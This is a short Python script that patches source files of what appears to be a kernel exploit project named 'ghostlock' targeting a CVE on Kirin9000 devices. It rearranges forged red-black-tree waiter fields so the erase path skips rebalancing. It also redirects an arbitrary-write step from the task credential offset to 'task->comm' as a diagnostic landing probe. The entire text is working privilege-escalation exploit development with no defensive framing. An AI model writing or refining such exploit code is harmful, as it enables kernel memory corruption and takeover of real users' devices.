p = r'E:\Kirin9000-43499\ghostlock-app\src\core\route\select_stack_route.cpp'
s = open(p, encoding='utf-8').read()

old = """            struct pselect_waiter_word words[] = {
                {2, write_pc, "tree_pc"},
                {3, 0, "tree_right"},
                {4, write_value, "tree_left"},
                {5, write_pc, "pi_pc"},
                {6, 0, "pi_right"},
                {7, write_value, "pi_left"},"""
new = """            /* Put the value in rb_right and leave rb_left NULL: that selects
             * the !tmp arm, which calls __rb_change_child(node, child, parent)
             * directly and never runs __rb_erase_color(). */
            struct pselect_waiter_word words[] = {
                {2, write_pc, "tree_pc"},
                {3, write_value, "tree_right"},
                {4, 0, "tree_left"},
                {5, write_pc, "pi_pc"},
                {6, write_value, "pi_right"},
                {7, 0, "pi_left"},"""
assert old in s
s = s.replace(old, new, 1)
open(p, 'w', encoding='utf-8', newline='\n').write(s)

# temporary landing probe: aim W2 at task->comm
b = r'E:\Kirin9000-43499\ghostlock-app\src\core\session\backend\cve_2026_43499_backend.cpp'
t = open(b, encoding='utf-8').read()
t = t.replace('session, "W2: cred", child_task + ghostlock::profile::task_cred_off(), 2,',
              'session, "W2: cred", child_task + ghostlock::profile::task_comm_off(), 2,'
              ' /* DIAG: comm landing probe */')
open(b, 'w', encoding='utf-8', newline='\n').write(t)
print('value moved to rb_right; W2 aimed at comm for the probe')
